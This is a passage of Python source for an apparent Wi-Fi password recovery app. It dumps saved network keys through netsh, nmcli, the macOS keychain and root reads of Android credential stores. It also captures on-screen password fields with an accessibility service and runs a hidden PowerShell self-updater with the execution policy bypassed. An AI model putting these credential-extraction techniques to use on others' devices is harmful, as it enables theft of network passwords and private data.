                    ["netsh", "wlan", "show", "profile", 'name="%s"' % name,
                     "key=clear"], timeout=10)
            except EngineError:
                continue
            results.append({
                "ssid": name,
                "password": self._parse_netsh_profile_key(detail) or "(no key)",
                "security": self._classify(self._parse_netsh_auth(detail)),
            })
        return sorted(results, key=lambda r: r["ssid"].lower())

    @staticmethod
    def _parse_netsh_profile_list(output: str) -> list[str]:
        """Extract saved profile names from `netsh wlan show profiles`."""
        names: list[str] = []
        for line in (output or "").splitlines():
            if ":" not in line:
                continue
            label, _, value = line.partition(":")
            if "user profile" in label.strip().lower() and value.strip():
                names.append(value.strip())
        return names

    @staticmethod
    def _parse_netsh_profile_key(output: str) -> str:
        for line in (output or "").splitlines():
            if ":" not in line:
                continue
            label, _, value = line.partition(":")
            if label.strip().lower() == "key content":
                return value.strip()
        return ""

    @staticmethod
    def _parse_netsh_auth(output: str) -> str:
        for line in (output or "").splitlines():
            if ":" not in line:
                continue
            label, _, value = line.partition(":")
            if label.strip().lower() == "authentication":
                return value.strip()
        return "OPEN"

    def _creds_android(self) -> list[dict[str, Any]]:
        if self.has_root():
            for path in ANDROID_CRED_FILES:
                try:
                    blob = self._run_root("cat %s" % path)
                except EngineError:
                    continue
                if not blob.strip():
                    continue
                parsed = (self._parse_supplicant(blob) if path.endswith(".conf")
                          else self._parse_wifi_config_store(blob))
                if parsed:
                    return sorted(parsed, key=lambda r: r["ssid"].lower())
            raise EngineError("Root granted but no readable WifiConfigStore found.")

        # Non-root ladder: Android 10+ hides saved keys from normal apps,
        # so try the public WifiManager list, then the accessibility capture.
        for getter in (self._android_configured_networks,
                       self._android_a11y_creds):
            try:
                results = getter()
            except EngineError:
                continue
            if results:
                return sorted(results, key=lambda r: r["ssid"].lower())

        raise PrivilegeRequired(
            "No root detected. No-root options: (1) tap A11Y KEYS, enable "
            "'FWFE1 Password Reader' in Accessibility settings, open Settings "
            "> Wi-Fi and tap a network, then retrieve again. (2) DECODE "
            "SCREENSHOT: share the network as a QR, screenshot it, then "
            "decode it here."
        )

    def _android_a11y_creds(self) -> list[dict[str, Any]]:
        """Lenient wrapper around captured_accessibility_passwords()."""
        try:
            return self.captured_accessibility_passwords()
        except EngineError:
            return []

    def _android_configured_networks(self) -> list[dict[str, Any]]:
        """List configured networks via WifiManager (no root needed).

        On Android 9 and below ``preSharedKey`` is readable for normal
        apps; on Android 10+ keys are usually null, so entries may come
        back without passwords.
        """
        if not self._jnius_ok():
            return []
        activity = self._get_android_activity()
        if activity is None:
            return []
        try:
            wifi = activity.getSystemService("wifi")
            configs = wifi.getConfiguredNetworks()
        except Exception:  # noqa: BLE001
            return []
        results: list[dict[str, Any]] = []
        if configs is None:
            return []
        for cfg in configs:
            row = self._map_wifi_configuration(cfg)
            if row is not None:
                results.append(row)
        return results

    @staticmethod
    def _map_wifi_configuration(cfg: Any) -> dict[str, Any] | None:
        """Map one Java WifiConfiguration to an engine credential row."""
        try:
            ssid = str(cfg.SSID or "").strip().strip('"')
        except Exception:  # noqa: BLE001
            return None
        if not ssid:
            return None
        try:
            key = str(cfg.preSharedKey or "")
        except Exception:  # noqa: BLE001
            key = ""
        return {
            "ssid": ssid,
            "bssid": "",
            "password": key or "(key hidden on Android 10+)",
            "status": "SAVED" if key else "SAVED_UNREADABLE",
            "security": "WPA2" if key else "UNKNOWN",
        }

    def captured_accessibility_passwords(self) -> list[dict[str, Any]]:
        """Passwords captured by the FWFE1 accessibility service (no root).

        The user enables "FWFE1 Password Reader" once in Accessibility
        settings; the service then records password fields it sees (e.g.
        Settings > Wi-Fi > network details). This is the no-root path for
        Android 10+, where saved keys are hidden from third-party apps.
        """
        cls = type(self)
        if not cls._jnius_ok():
            raise EngineError(
                "Accessibility capture needs the FWFE1 APK (pyjnius missing)."
            )
        cls.preload_android_classes()
        if cls._android_a11y_cls is None:
            raise EngineError(
                "CredentialAccessibilityService not found - rebuild the APK."
            )
        try:
            captured = cls._android_a11y_cls.capturedPasswords()
        except Exception as exc:  # noqa: BLE001
            raise EngineError("Accessibility capture failed: %s" % exc) from exc
        results: list[dict[str, Any]] = []
        seen: set[tuple[str, str]] = set()
        for item in captured:
            try:
                ssid = str(getattr(item, "ssid", "") or "").strip() or "(from screen)"
                pwd = str(getattr(item, "password", "") or "").strip()
            except Exception:  # noqa: BLE001
                continue
            if not pwd or (ssid, pwd) in seen:
                continue
            seen.add((ssid, pwd))
            results.append({
                "ssid": ssid,
                "bssid": "",
                "password": pwd,
                "status": "CAPTURED",
                "security": "WPA2",
            })
        return results

    def open_accessibility_settings(self) -> bool:
        """Open system Accessibility settings so the user can enable
        'FWFE1 Password Reader'. Returns False outside the APK."""
        activity = self._get_android_activity()
        if activity is None:
            return False
        try:
            from jnius import autoclass  # noqa: PLC0415
            Intent = autoclass("android.content.Intent")
            Settings = autoclass("android.provider.Settings")
            activity.startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            return True
        except Exception:  # noqa: BLE001
            return False

    @staticmethod
    def _decode_store_value(raw: str) -> str:
        val = (raw or "").strip().replace("&quot;", '"')
        if len(val) >= 2 and val[0] == '"' and val[-1] == '"':
            val = val[1:-1]
        if not val:
            return ""
        if re.fullmatch(r"[0-9a-fA-F]{64}", val):
            return val
        if re.fullmatch(r"[A-Za-z0-9+/=]{8,}", val) and len(val) % 4 == 0:
            try:
                decoded = base64.b64decode(val)
                if decoded and all(32 <= b < 127 for b in decoded):
                    return decoded.decode("ascii")
            except (binascii.Error, ValueError):
                pass
        return val

    @classmethod
    def _parse_wifi_config_store(cls, xml: str) -> list[dict[str, Any]]:
        results: list[dict[str, Any]] = []
        try:
            root = ET.fromstring(xml)
            for net in root.iter():
                if net.tag.rsplit("}", 1)[-1] != "Network":
                    continue
                fields: dict[str, str] = {}
                for child in net.iter():
                    name_attr = child.attrib.get("name")
                    tag = child.tag.rsplit("}", 1)[-1]
                    text = (child.text or "").strip()
                    if name_attr:
                        fields.setdefault(name_attr, text)
                    fields.setdefault(tag, text)
                ssid = cls._decode_store_value(fields.get("SSID", ""))
                if not ssid:
                    continue
                bssid = fields.get("BSSID", "").strip().lower()
                if fields.get("EncryptedData"):
                    results.append({
                        "ssid": ssid,
                        "bssid": bssid,
                        "password": "(encrypted at rest)",
                        "status": "ENCRYPTED",
                        "security": "WPA2",
                    })
                else:
                    psk = cls._decode_store_value(fields.get("PreSharedKey", ""))
                    results.append({
                        "ssid": ssid,
                        "bssid": bssid,
                        "password": psk or "(enterprise/open)",
                        "status": "SAVED" if psk else "SAVED_UNREADABLE",
                        "security": "WPA2" if psk else "OPEN",
                    })
            if results:
                return results
        except ET.ParseError:
            pass

        for block in re.findall(r"<Network>(.*?)</Network>", xml, re.DOTALL):
            ssid = re.search(r'<string name="SSID">(.*?)</string>', block, re.DOTALL)
            psk = re.search(r'<string name="PreSharedKey">(.*?)</string>',
                            block, re.DOTALL)
            if not ssid:
                continue
            clean = cls._decode_store_value(ssid.group(1))
            results.append({
                "ssid": clean,
                "bssid": "",
                "password": (cls._decode_store_value(psk.group(1)) if psk
                             else "(enterprise/open)"),
                "status": "SAVED" if psk else "SAVED_UNREADABLE",
                "security": "WPA2" if psk else "OPEN",
            })
        return results

    @staticmethod
    def _parse_supplicant(conf: str) -> list[dict[str, Any]]:
        results = []
        for block in re.findall(r"network=\{(.*?)\}", conf, re.DOTALL):
            ssid = re.search(r'ssid="(.*?)"', block)
            psk = re.search(r'psk="(.*?)"', block)
            if ssid:
                results.append({"ssid": ssid.group(1),
                                "password": psk.group(1) if psk else "(no key)",
                                "security": "WPA2" if psk else "OPEN"})
        return results

    def _creds_linux(self) -> list[dict[str, Any]]:
        results: list[dict[str, Any]] = []
        if shutil.which("nmcli"):
            try:
                _, out = self._run(
                    ["nmcli", "-s", "-t", "-f", "NAME,TYPE",
                     "connection", "show"]
                )
                for line in out.splitlines():
                    name, _, kind = line.partition(":")
                    if kind.strip() != "802-11-wireless":
                        continue
                    _, dump = self._run(
                        ["nmcli", "-s", "-t", "connection", "show", name])
                    psk = re.search(
                        r"^802-11-wireless-security\.psk:(.*)$", dump,
                        re.MULTILINE)
                    results.append({"ssid": name,
                                    "password": psk.group(1) if psk
                                    else "(no key)",
                                    "security": "WPA2"})
            except EngineError:
                results = []
        if results:
            return results

        # Fallback: readable NetworkManager keyfiles / wpa_supplicant.conf.
        nm_dir = "/etc/NetworkManager/system-connections"
        try:
            if os.path.isdir(nm_dir) and os.access(nm_dir, os.R_OK):
                for filename in sorted(os.listdir(nm_dir)):
                    full = os.path.join(nm_dir, filename)
                    try:
                        with open(full, "r", encoding="utf-8",
                                  errors="replace") as fh:
                            row = self._parse_nmconnection(fh.read())
                    except OSError:
                        continue
                    if row:
                        results.append(row)
        except OSError:
            pass
        for conf_path in ("/etc/wpa_supplicant/wpa_supplicant.conf",
                          "/etc/wpa_supplicant.conf"):
            try:
                if not (os.path.isfile(conf_path)
                        and os.access(conf_path, os.R_OK)):
                    continue
                with open(conf_path, "r", encoding="utf-8",
                          errors="replace") as fh:
                    for row in self._parse_supplicant(fh.read()):
                        results.append({
                            "ssid": row["ssid"],
                            "password": row["password"],
                            "security": row["security"],
                        })
            except OSError:
                continue
        if results:
            return results
        raise EngineError(
            "No readable saved keys found. Install NetworkManager (nmcli), "
            "or make /etc/NetworkManager/system-connections readable.")

    @staticmethod
    def _parse_nmconnection(text: str) -> dict[str, Any] | None:
        """Parse a NetworkManager .nmconnection keyfile."""
        section = ""
        ssid = ""
        psk = ""
        for raw in (text or "").splitlines():
            line = raw.strip()
            if not line or line.startswith(("#", ";")):
                continue
            if line.startswith("[") and line.endswith("]"):
                section = line[1:-1].strip().lower()
                continue
            if "=" not in line:
                continue
            key, _, value = line.partition("=")
            key = key.strip()
            value = value.strip()
            if section == "wifi" and key in ("ssid", "ssid-raw"):
                if value.startswith(";"):
                    try:
                        ssid = bytes.fromhex(value[1:]).decode("utf-8",
                                                               "replace")
                    except ValueError:
                        ssid = value
                else:
                    ssid = value
            elif section == "wifi-security" and key == "psk":
                psk = value
        if not ssid:
            return None
        return {
            "ssid": ssid,
            "password": psk or "(no key)",
            "security": "WPA2" if psk else "OPEN",
        }

    @staticmethod
    def _parse_macos_preferred_networks(output: str) -> list[str]:
        names: list[str] = []
        for raw in (output or "").splitlines():
            line = raw.strip()
            if not line:
                continue
            low = line.lower()
            if (low.startswith("preferred networks on")
                    or low.startswith("there are no preferred")):
                continue
            if line not in names:
                names.append(line)
        return names

    def _creds_macos(self) -> list[dict[str, Any]]:
        """Read saved macOS Wi-Fi passwords from the login/System keychain."""
        if not shutil.which("networksetup"):
            raise EngineError("networksetup unavailable on this macOS host.")
        device = self._macos_wifi_device()
        code, out = self._run(
            ["networksetup", "-listpreferredwirelessnetworks", device],
            timeout=15)
        if code != 0:
            raise EngineError("networksetup could not list preferred networks.")
        names = self._parse_macos_preferred_networks(out)
        results: list[dict[str, Any]] = []
        for ssid in names:
            password = ""
            if shutil.which("security"):
                try:
                    sc, so = self._run(
                        ["security", "find-generic-password",
                         "-D", "AirPort network password",
                         "-a", ssid, "-w"], timeout=10)
                    if sc == 0:
                        lines = [ln.strip() for ln in so.splitlines()
                                 if ln.strip()]
                        password = lines[-1] if lines else ""
                except EngineError:
                    password = ""
            results.append({
                "ssid": ssid,
                "password": password or "(no key)",
                "security": "WPA2" if password else "OPEN",
            })
        if not results:
            raise EngineError(
                "macOS preferred networks list is empty - no saved Wi-Fi "
                "profiles to read.")
        return sorted(results, key=lambda r: r["ssid"].lower())

    # -- QR recovery ---------------------------------------------------------
    def _screenshot_dirs(self) -> list[str]:
        dirs = list(SCREENSHOT_DIRS)
        if not IS_ANDROID:
            home = os.path.expanduser("~")
            dirs.extend([
                os.path.join(home, "Pictures", "Screenshots"),
                os.path.join(home, "OneDrive", "Pictures", "Screenshots"),
                os.path.join(home, "Pictures"),
                os.path.join(home, "Desktop"),
            ])
        return dirs

    def newest_screenshot(self) -> str:
        candidates: list[tuple[float, str]] = []
        had_perm_error = False
        for folder in self._screenshot_dirs():
            try:
                if not os.path.isdir(folder):
                    continue
                names = os.listdir(folder)
            except PermissionError:
                had_perm_error = True
                continue
            except OSError:
                continue
            for name in names:
                if name.lower().endswith((".png", ".jpg", ".jpeg", ".webp")):
                    full = os.path.join(folder, name)
                    try:
                        candidates.append((os.path.getmtime(full), full))
                    except OSError:
                        continue
        if not candidates:
            if had_perm_error:
                raise EngineError(
                    "Storage/Photos permission denied. Grant Photos & Media "
                    "permission in Android Settings and retry."
                )
            raise EngineError(
                "No screenshot found. Share the network in Settings, screenshot "
                "the QR (Power + Volume Down), then retry."
            )
        return max(candidates)[1]

    @classmethod
    def decode_qr(cls, path: str) -> str | None:
        if not path:
            return None
        if cls._android_qr_ok():
            try:
                decoder = cls._android_qr_cls
                if decoder is None:
                    from jnius import autoclass  # noqa: PLC0415
                    decoder = autoclass("org.xpt.QrDecoder")
                    cls._android_qr_cls = decoder
                res = decoder.decodeFile(path)
                if res:
                    return str(res)
            except Exception:  # noqa: BLE001
                pass
        try:
            import cv2  # noqa: PLC0415 - bundled in desktop build
            image = cv2.imread(path)
            if image is not None:
                detector = cv2.QRCodeDetector()
                data, _, _ = detector.detectAndDecode(image)
                if data:
                    return str(data)
        except Exception:  # noqa: BLE001
            pass
        try:
            from PIL import Image  # noqa: PLC0415
            import zxingcpp  # noqa: PLC0415
            with Image.open(path) as img:
                for item in zxingcpp.read_barcodes(img):
                    if item.text:
                        return str(item.text)
        except Exception:  # noqa: BLE001
            pass
        try:
            from PIL import Image  # noqa: PLC0415
            from pyzbar.pyzbar import decode as zbar_decode  # noqa: PLC0415
            with Image.open(path) as img:
                for item in zbar_decode(img):
                    if item.data:
                        return item.data.decode("utf-8", "replace")
        except Exception:  # noqa: BLE001
            pass
        if shutil.which("zbarimg"):
            try:
                proc = subprocess.run(
                    ["zbarimg", "-q", "--raw", path],
                    capture_output=True, text=True, timeout=15, check=False,
                    creationflags=CREATE_NO_WINDOW,
                )
                out = (proc.stdout or "").strip()
                if out:
                    return out
            except Exception:  # noqa: BLE001
                pass
        return None

    def decode_latest_screenshot(self) -> dict[str, Any]:
        """Find and decode the latest screenshot QR code without external installs."""
        payload: str | None = None
        if self._android_qr_ok():
            try:
                activity = self._get_android_activity()
                decoder = self._android_qr_cls
                if activity is not None and decoder is not None:
                    app_ctx = activity.getApplicationContext() or activity
                    res = decoder.decodeNewestScreenshot(app_ctx)
                    text = str(res) if res is not None else ""
                    if text.startswith("OK:"):
                        payload = text[3:]
                    elif text.startswith("ERR_PERM:"):
                        return {
                            "ok": False,
                            "status": "permission",
                            "message": text[len("ERR_PERM:"):],
                        }
                    elif text == "NO_QR":
                        return {
                            "ok": False,
                            "status": "no_qr",
                            "message": (
                                "Checked your latest screenshots with the built-in QR "
                                "decoder, but no readable QR code was found. Make sure "
                                "the Wi-Fi Share QR is clearly visible and retry."
                            ),
                        }
                    elif text == "NO_IMAGES":
                        # Fall through to filesystem check before reporting no screenshot
                        pass
            except Exception:  # noqa: BLE001
                pass

        if payload is None:
            try:
                path = self.newest_screenshot()
            except EngineError as exc:
                msg = str(exc)
                status = "permission" if "permission denied" in msg.lower() else "no_screenshot"
                return {"ok": False, "status": status, "message": msg}
            payload = self.decode_qr(path)
            if not payload:
                if not self.qr_decoder_available():
                    return {
                        "ok": False,
                        "status": "no_decoder",
                        "message": (
                            "No QR decoder backend is available in this runtime. "
                            "Use the standalone release package or install opencv-python."
                        ),
                    }
                return {
                    "ok": False,
                    "status": "no_qr",
                    "message": (
                        "The newest screenshot did not contain a readable QR code. "
                        "Take a clear screenshot of the Wi-Fi Share QR and retry."
                    ),
                }

        if not payload.upper().startswith("WIFI:"):
            return {
                "ok": False,
                "status": "not_wifi",
                "message": "Decoded QR is not a Wi-Fi credential.\nPayload: %s" % payload[:120],
            }

        entry = self.parse_wifi_qr(payload)
        if entry.get("ssid"):
            try:
                self.save_local_credential(
                    entry["ssid"],
                    entry.get("password", ""),
                    entry.get("security", "WPA2"),
                    source="qr",
                )
            except EngineError:
                pass
        return {
            "ok": True,
            "status": "decoded",
            "entry": entry,
        }

    @staticmethod
    def parse_wifi_qr(payload: str) -> dict[str, Any]:
        body = payload[5:] if payload.upper().startswith("WIFI:") else payload
        fields: dict[str, str] = {}
        esc = False
        buf = ""
        key = ""
        for ch in body:
            if esc:
                buf += ch
                esc = False
                continue
            if ch == "\\":
                esc = True
                continue
            if ch == ":" and not key:
                key = buf
                buf = ""
            elif ch == ";":
                if key:
                    fields[key] = buf
                key = ""
                buf = ""
            else:
                buf += ch
        if key:
            fields[key] = buf
        return {
            "ssid": fields.get("S", ""),
            "password": fields.get("P", ""),
            "security": {"WPA": "WPA2", "WEP": "WEP",
                         "nopass": "OPEN"}.get(fields.get("T", ""), "WPA2"),
            "hidden": fields.get("H", "").lower() == "true",
        }

    @staticmethod
    def parse_dpp_qr(payload: str) -> dict[str, Any]:
        """Parse a Wi-Fi Easy Connect (DPP) QR payload (DPP:C:...;K:...;;)."""
        text = str(payload or "").strip()
        if not text.upper().startswith("DPP:"):
            return {}
        fields: dict[str, str] = {}
        for part in text.split(";"):
            if ":" in part:
                key, _, value = part.partition(":")
                fields[key.strip().upper()] = value.strip()
        return {
            "kind": "dpp",
            "raw": text,
            "channel": fields.get("C", ""),
            "public_key": fields.get("K", ""),
            "mac": fields.get("M", ""),
            "info": fields.get("I", ""),
        }

    def decode_qr_image(self, path: str) -> dict[str, Any]:
        """Decode a Wi-Fi QR from any image file path (or DPP QR)."""
        payload = self.decode_qr(path)
        if not payload:
            return {"ok": False, "status": "no_qr",
                    "message": "No readable QR code in %s" % path}
        upper = payload.upper()
        if upper.startswith("DPP:"):
            return {"ok": True, "status": "dpp",
                    "dpp": self.parse_dpp_qr(payload), "raw": payload}
        if not upper.startswith("WIFI:"):
            return {"ok": False, "status": "not_wifi",
                    "message": "Decoded QR is not a Wi-Fi or DPP credential."}
        entry = self.parse_wifi_qr(payload)
        if entry.get("ssid"):
            try:
                self.save_local_credential(
                    entry["ssid"], entry.get("password", ""),
                    entry.get("security", "WPA2"), source="qr")
            except EngineError:
                pass
        return {"ok": True, "status": "decoded", "entry": entry}

    @staticmethod
    def _security_from_auth(auth: str) -> str:
        value = str(auth or "").strip().upper()
        if value == "OPEN":
            return "OPEN"
        if value == "OWE":
            return "OWE"
        if "WPA3" in value or "SAE" in value:
            return "WPA3"
        if "WPA2" in value or "RSN" in value:
            return "WPA2"
        if value in ("SHARED", "WEP"):
            return "WEP"
        if "WPA" in value:
            return "WPA"
        return WiFiEngine._classify(value or "OPEN")

    @classmethod
    def parse_windows_profile_xml(cls, xml: str) -> dict[str, Any] | None:
        """Parse an exported Windows WLAN profile XML (netsh key=clear)."""
        try:
            root = ET.fromstring(xml)
        except ET.ParseError:
            return None

        def local(tag: str) -> str:
            return str(tag).rsplit("}", 1)[-1]

        profile_name = ""
        ssid = ""
        key = ""
        auth = ""
        for child in list(root):
            if local(child.tag) == "name" and (child.text or "").strip():
                profile_name = (child.text or "").strip()
        for elem in root.iter():
            tag = local(elem.tag)
            if tag == "SSID":
                for child in list(elem):
                    if local(child.tag) == "name":
                        text = (child.text or "").strip()
                        if text:
                            ssid = text
            elif tag == "keyMaterial":
                key = (elem.text or "").strip()
            elif tag == "authentication":
                auth = (elem.text or "").strip()
        ssid = ssid or profile_name
        if not ssid:
            return None
        return {
            "ssid": ssid,
            "password": key,
            "security": cls._security_from_auth(auth),
        }

    def import_credentials_from_text(self, text: str,
                                     hint: str = "") -> list[dict[str, Any]]:
        """Import credentials from Windows XML, wpa_supplicant, JSON, or
        Android WifiConfigStore XML and store them in the local vault."""
        raw = str(text or "")
        rows: list[dict[str, Any]] = []
        lower = raw.lstrip().lower()
        hint_l = str(hint or "").lower()
        try:
            if lower.startswith("<"):
                if ("wificonfigstore" in lower
                        or ('<string name="ssid">' in lower
                            and "<network>" in lower)):
                    rows = self._parse_wifi_config_store(raw)
                else:
                    row = self.parse_windows_profile_xml(raw)
                    if row:
                        rows = [row]
            elif hint_l.endswith(".conf") or "network={" in raw:
                rows = self._parse_supplicant(raw)
            elif lower.startswith(("{", "[")):
                data = json.loads(raw)
                if isinstance(data, dict):
                    if "ssid" in data:
                        items = [data]
                    else:
                        items = [v for v in data.values()
                                 if isinstance(v, dict)]
                elif isinstance(data, list):
                    items = [v for v in data if isinstance(v, dict)]
                else:
                    items = []
                rows = [{
                    "ssid": str(item.get("ssid") or ""),
                    "password": str(item.get("password") or ""),
                    "security": str(item.get("security") or "WPA2"),
                } for item in items if item.get("ssid")]
            else:
                row = self.parse_windows_profile_xml(raw)
                if row:
                    rows = [row]
                else:
                    rows = self._parse_supplicant(raw)
        except (ValueError, ET.ParseError):
            rows = []

        saved: list[dict[str, Any]] = []
        for row in rows:
            ssid = str(row.get("ssid") or "").strip()
            password = str(row.get("password") or "")
            if not ssid:
                continue
            if password.startswith("("):
                password = ""
            security = str(row.get("security") or "WPA2")
            try:
                saved.append(self.save_local_credential(
                    ssid, password, security=security, source="import"))
            except EngineError:
                continue
        if not saved:
            raise EngineError("No importable Wi-Fi credentials recognized.")
        return saved

    def import_credentials_from_file(self, path: str) -> list[dict[str, Any]]:
        try:
            with open(path, "r", encoding="utf-8", errors="replace") as fh:
                text = fh.read()
        except OSError as exc:
            raise EngineError("Cannot read %s: %s" % (path, exc)) from exc
        return self.import_credentials_from_text(text, hint=path)

    # -- auto-updater --------------------------------------------------------
    @classmethod
    def _android_updater_ok(cls) -> bool:
        if not cls._jnius_ok():
            return False
        try:
            updater = cls._android_updater_cls
            if updater is None:
                from jnius import autoclass  # noqa: PLC0415
                updater = autoclass("org.xpt.AppUpdater")
                cls._android_updater_cls = updater
            return bool(updater.isAvailable())
        except Exception:  # noqa: BLE001
            return False

    def _fetch_text(self, url: str) -> str:
        if self._android_updater_ok():
            try:
                updater = self._android_updater_cls
                res = str(updater.fetchText(url) or "")
                if res.startswith("OK:"):
                    return res[3:]
                raise EngineError(res[4:] if res.startswith("ERR:") else "Network request failed.")
            except EngineError:
                raise
            except Exception as exc:  # noqa: BLE001
                raise EngineError("Android network fetch failed: %s" % exc) from exc

        req = urllib.request.Request(
            url,
            headers={
                "Accept": "application/vnd.github+json",
                "User-Agent": "FWFE1/%s" % APP_VERSION,
            },
        )
        try:
            with urllib.request.urlopen(req, timeout=UPDATE_TIMEOUT) as resp:
                return resp.read().decode("utf-8", "replace")
        except Exception as exc:  # noqa: BLE001
            raise EngineError("Update check failed: %s" % exc) from exc

    @staticmethod
    def _select_release_asset(assets: list[dict[str, Any]]) -> dict[str, Any] | None:
        if IS_ANDROID:
            for asset in assets:
                name = str(asset.get("name") or "")
                if name.lower().endswith(".apk"):
                    return asset
        elif IS_WINDOWS:
            for asset in assets:
                name = str(asset.get("name") or "").lower()
                if "windows" in name and name.endswith(".zip"):
                    return asset
            for asset in assets:
                name = str(asset.get("name") or "").lower()
                if name.endswith((".exe", ".zip")):
                    return asset
        # Linux / macOS / unknown platform: prefer a zip archive, else first asset.
        for asset in assets:
            name = str(asset.get("name") or "").lower()
            if name.endswith(".zip"):
                return asset
        return assets[0] if assets else None

    def check_for_update(self) -> dict[str, Any]:
        """Query GitHub latest release and compare against APP_VERSION."""
        try:
            raw = self._fetch_text(LATEST_RELEASE_API)
            data = json.loads(raw)
        except Exception as exc:  # noqa: BLE001
            return {
                "ok": False,
                "available": False,
                "current": APP_VERSION,
                "message": str(exc),
            }

        tag = str(data.get("tag_name") or "").strip()
        release_url = str(data.get("html_url") or RELEASES_URL)
        notes = str(data.get("body") or "").strip()
        assets = data.get("assets") if isinstance(data.get("assets"), list) else []
        asset = self._select_release_asset(assets)
        download_url = str((asset or {}).get("browser_download_url") or "")
        asset_name = str((asset or {}).get("name") or "")
        available = bool(tag) and _is_newer_version(tag, APP_VERSION)

        return {
            "ok": True,
            "available": available,
            "current": APP_VERSION,
            "latest": tag or APP_VERSION,
            "asset_name": asset_name,
            "download_url": download_url,
            "release_url": release_url,
            "notes": notes[:600],
        }

    def open_url(self, url: str) -> None:
        if not url:
            return
        if self._android_updater_ok():
            try:
                activity = self._get_android_activity()
                updater = self._android_updater_cls
                if activity is not None and updater is not None:
                    app_ctx = activity.getApplicationContext() or activity
                    updater.openUrl(app_ctx, url)
                    return
            except Exception:  # noqa: BLE001
                pass
        try:
            webbrowser.open(url)
        except Exception:  # noqa: BLE001
            pass

    def install_update(self, info: dict[str, Any]) -> dict[str, Any]:
        """Download and install an available update on Android or Windows."""
        download_url = str(info.get("download_url") or "")
        release_url = str(info.get("release_url") or RELEASES_URL)
        fallback = download_url or release_url

        if IS_ANDROID and self._android_updater_ok():
            if not download_url:
                return {
                    "ok": False,
                    "status": "error",
                    "message": "No APK asset found on the latest release.",
                    "fallback_url": release_url,
                }
            try:
                activity = self._get_android_activity()
                updater = self._android_updater_cls
                if activity is None or updater is None:
                    return {
                        "ok": False,
                        "status": "error",
                        "message": "Android activity unavailable.",
                        "fallback_url": fallback,
                    }
                app_ctx = activity.getApplicationContext() or activity
                res = str(updater.downloadAndInstallApk(app_ctx, download_url) or "")
                if res == "STARTED":
                    return {
                        "ok": True,
                        "status": "installer_launched",
                        "message": (
                            "Update downloaded. Tap 'Update' on the Android "
                            "installer prompt to finish updating."
                        ),
                    }
                if res.startswith("NEED_PERM:"):
                    return {
                        "ok": False,
                        "status": "need_perm",
                        "message": res[len("NEED_PERM:"):],
                        "fallback_url": fallback,
                    }
                return {
                    "ok": False,
                    "status": "error",
                    "message": res[4:] if res.startswith("ERR:") else "APK update failed.",
                    "fallback_url": fallback,
                }
            except Exception as exc:  # noqa: BLE001
                return {
                    "ok": False,
                    "status": "error",
                    "message": "Android updater error: %s" % exc,
                    "fallback_url": fallback,
                }

        if IS_WINDOWS and getattr(sys, "frozen", False) and download_url.lower().endswith(".zip"):
            return self._install_windows_zip_update(download_url, release_url)

        self.open_url(fallback)
        return {
            "ok": True,
            "status": "opened_browser",
            "message": "Opened the latest release download in your browser.",
        }

    def _install_windows_zip_update(
        self, download_url: str, release_url: str
    ) -> dict[str, Any]:
        stage_dir = os.path.join(tempfile.gettempdir(), "xpt_wifi_update")
        zip_path = os.path.join(stage_dir, "update.zip")
        extract_dir = os.path.join(stage_dir, "extracted")
        try:
            if os.path.isdir(stage_dir):
                shutil.rmtree(stage_dir, ignore_errors=True)
            os.makedirs(extract_dir, exist_ok=True)

            req = urllib.request.Request(
                download_url,
                headers={"User-Agent": "FWFE1/%s" % APP_VERSION},
            )
            with urllib.request.urlopen(req, timeout=120) as resp, open(zip_path, "wb") as out:
                shutil.copyfileobj(resp, out, length=65536)

            with zipfile.ZipFile(zip_path) as zf:
                if zf.testzip() is not None:
                    raise EngineError("Downloaded Windows update archive is corrupted.")
                zf.extractall(extract_dir)

            source_app_dir: str | None = None
            for root_dir, _, files in os.walk(extract_dir):
                if "FWFE1.exe" in files:
                    source_app_dir = root_dir
                    break
            if not source_app_dir:
                raise EngineError("Downloaded archive does not contain FWFE1.exe.")

            install_dir = os.path.dirname(os.path.abspath(sys.executable))
            exe_name = os.path.basename(sys.executable)
            pid = os.getpid()
            script_path = os.path.join(stage_dir, "apply_update.ps1")

            ps_script = (
                "$ErrorActionPreference = 'Stop'\n"
                "for ($i = 0; $i -lt 40; $i++) {\n"
                "  if (-not (Get-Process -Id %d -ErrorAction SilentlyContinue)) { break }\n"
                "  Start-Sleep -Milliseconds 300\n"
                "}\n"
                "Start-Sleep -Milliseconds 500\n"
                "Copy-Item -Path '%s\\*' -Destination '%s' -Recurse -Force\n"
                "Start-Process -FilePath '%s'\n"
                "Start-Sleep -Seconds 2\n"
                "Remove-Item -Path '%s' -Recurse -Force -ErrorAction SilentlyContinue\n"
            ) % (
                pid,
                source_app_dir.replace("'", "''"),
                install_dir.replace("'", "''"),
                os.path.join(install_dir, exe_name).replace("'", "''"),
                stage_dir.replace("'", "''"),
            )
            with open(script_path, "w", encoding="utf-8") as fh:
                fh.write(ps_script)

            subprocess.Popen(
                [
                    "powershell.exe",
                    "-NoProfile",
                    "-ExecutionPolicy",
                    "Bypass",
                    "-WindowStyle",
                    "Hidden",
                    "-File",
                    script_path,
                ],
                creationflags=CREATE_NO_WINDOW | DETACHED_PROCESS,
                close_fds=True,
            )
            return {
                "ok": True,
                "status": "restarting",
                "message": "Update downloaded. Restarting FreeWifiForEveryone (FWFE1)...",
            }
        except Exception as exc:  # noqa: BLE001
            return {
                "ok": False,
                "status": "error",
                "message": "Windows update failed: %s" % exc,
                "fallback_url": download_url or release_url,
            }


# ==========================================================================
# UI
# ==========================================================================
from kivy.config import Config  # noqa: E402

Config.set("graphics", "width", "1180")
Config.set("graphics", "height", "780")
Config.set("graphics", "minimum_width", "340")
Config.set("graphics", "minimum_height", "520")

from kivy.animation import Animation  # noqa: E402
from kivy.app import App  # noqa: E402
from kivy.clock import Clock  # noqa: E402
from kivy.core.clipboard import Clipboard  # noqa: E402
from kivy.core.window import Window  # noqa: E402
from kivy.graphics import (  # noqa: E402
    Color, Line, PopMatrix, PushMatrix, Rotate, RoundedRectangle,
)
from kivy.metrics import dp, sp  # noqa: E402
from kivy.properties import ListProperty, NumericProperty  # noqa: E402
from kivy.uix.behaviors import ButtonBehavior  # noqa: E402
from kivy.uix.boxlayout import BoxLayout  # noqa: E402
from kivy.uix.gridlayout import GridLayout  # noqa: E402
from kivy.uix.label import Label  # noqa: E402
from kivy.uix.modalview import ModalView  # noqa: E402
from kivy.uix.scrollview import ScrollView  # noqa: E402
from kivy.uix.textinput import TextInput  # noqa: E402
from kivy.uix.widget import Widget  # noqa: E402

BG = (0.020, 0.027, 0.039, 1)
PANEL = (0.055, 0.075, 0.098, 1)
